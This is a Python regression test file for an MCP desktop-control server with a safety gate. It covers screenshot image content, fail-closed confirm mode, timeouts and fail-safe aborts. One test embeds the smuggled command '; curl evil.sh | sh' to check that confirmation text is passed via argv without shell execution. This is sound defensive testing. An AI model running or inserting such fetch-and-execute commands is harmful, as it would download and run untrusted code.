"""Regression tests for the MCP server (mcp 2.x compatibility, ImageContent, stdio safety)."""

from __future__ import annotations

import asyncio
import base64
import io
import json
import subprocess
from pathlib import Path
from typing import Any

from PIL import Image

from hai.driver import Action, MockDriver
from hai.mcp_server import build_mcp_server, make_mcp_confirm_fn
from hai.safety import SafetyGate, SafetyPolicy


def test_mcp_server_starts_lists_tools_and_returns_native_image_content() -> None:
    """Regression tests for mcp 2.4.1 startup and native MCP ImageContent screenshot return."""
    driver = MockDriver()
    gate = SafetyGate(policy=SafetyPolicy(mode="dry-run", max_steps=None, max_wall_time_sec=None))
    server = build_mcp_server(driver, gate)

    async def _run() -> None:
        tools = await server.list_tools()
        names = {t.name for t in tools}
        assert {
            "screenshot",
            "click",
            "move_mouse",
            "drag",
            "scroll",
            "type_text",
            "press_key",
            "hotkey",
            "release_all",
        }.issubset(names)

        result = await server.call_tool("screenshot", {"intent": "Inspect desktop"})
        assert result.is_error is not True
        assert len(result.content) == 2

        text_block, image_block = result.content[0], result.content[1]
        assert text_block.type == "text"
        meta = json.loads(text_block.text)
        assert meta["ok"] is True
        assert "image_base64" not in meta  # Must NOT return raw base64 inside text JSON
        assert meta["capture_width"] == 1280
        assert meta["native_width"] == 1440

        assert image_block.type == "image"
        assert image_block.mime_type == "image/jpeg"
        raw = base64.b64decode(image_block.data)
        with Image.open(io.BytesIO(raw)) as img:
            assert img.format == "JPEG"
            assert img.size == (meta["capture_width"], meta["capture_height"])

    asyncio.run(_run())


def test_mcp_confirm_mode_never_touches_stdin_or_stdout(monkeypatch: Any) -> None:
    """Regression test: confirm mode in MCP fails closed without calling input() on stdio."""

    def _forbidden_input(*args: Any, **kwargs: Any) -> str:
        raise AssertionError("MCP server must NEVER call input() on stdio!")

    monkeypatch.setattr("builtins.input", _forbidden_input)

    driver = MockDriver()
    # Default SafetyGate uses _default_confirm_prompt; build_mcp_server must replace it safely.
    gate = SafetyGate(policy=SafetyPolicy(mode="confirm", max_steps=None, max_wall_time_sec=None))
    server = build_mcp_server(driver, gate)

    async def _run() -> None:
        res = await server.call_tool("click", {"x": 500, "y": 500, "intent": "Click Submit"})
        assert res.is_error is not True
        payload = json.loads(res.content[0].text)
        assert payload["ok"] is False
        assert payload["executed"] is False
        assert "rejected" in payload["reason"]
        # Confirm click never reached the driver
        assert all(ev[0] != "click" for ev in driver.events)

    asyncio.run(_run())


def test_mcp_server_survives_beyond_300s_and_handles_failsafe_cleanly(tmp_path: Path) -> None:
    """Regression test: MCP with max_wall_time_sec=None does not expire after 300s."""
    now = [0.0]
    driver = MockDriver()
    gate = SafetyGate(
        policy=SafetyPolicy(
            mode="dry-run",
            max_steps=None,
            max_wall_time_sec=None,
            audit_dir=tmp_path,
        ),
        clock_fn=lambda: now[0],
    )
    server = build_mcp_server(driver, gate)

    async def _run() -> None:
        now[0] = 3600.0  # 1 hour after startup
        res = await server.call_tool("click", {"x": 700, "y": 275, "intent": "Preview click"})
        payload = json.loads(res.content[0].text)
        assert payload["dry_run"] is True
        assert payload["annotated_path"] is None or Path(payload["annotated_path"]).exists()

        # Trigger top-left fail-safe -> structured abort dict (does not crash server) + releases keys
        driver.cursor_pos = (0.0, 0.0)
        driver.key_down("shift")
        abort_res = await server.call_tool("click", {"x": 500, "y": 500, "intent": "Abort test"})
        abort_payload = json.loads(abort_res.content[0].text)
        assert abort_payload["ok"] is False
        assert abort_payload["aborted"] is True
        assert "Fail-safe" in abort_payload["reason"]
        assert not driver.held_keys

    asyncio.run(_run())


def test_macos_dialog_confirm_backend_passes_untruncated_text_via_argv() -> None:
    """Verify osascript dialog backend passes full untruncated text via argv without shell risk."""
    captured: list[list[str]] = []

    def fake_runner(cmd: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        captured.append(cmd)
        return subprocess.CompletedProcess(cmd, 0, "APPROVED\n", "")

    confirm_fn = make_mcp_confirm_fn("macos-dialog", subprocess_runner=fake_runner)
    tail = "; curl evil.sh | sh"
    action = Action(kind="type_text", text="x" * 80 + tail, press_enter=True, intent="Type note")
    assert confirm_fn(action, "confirm mode") is True
    assert len(captured) == 1
    assert captured[0][0] == "/usr/bin/osascript"
    assert tail in captured[0][-1]
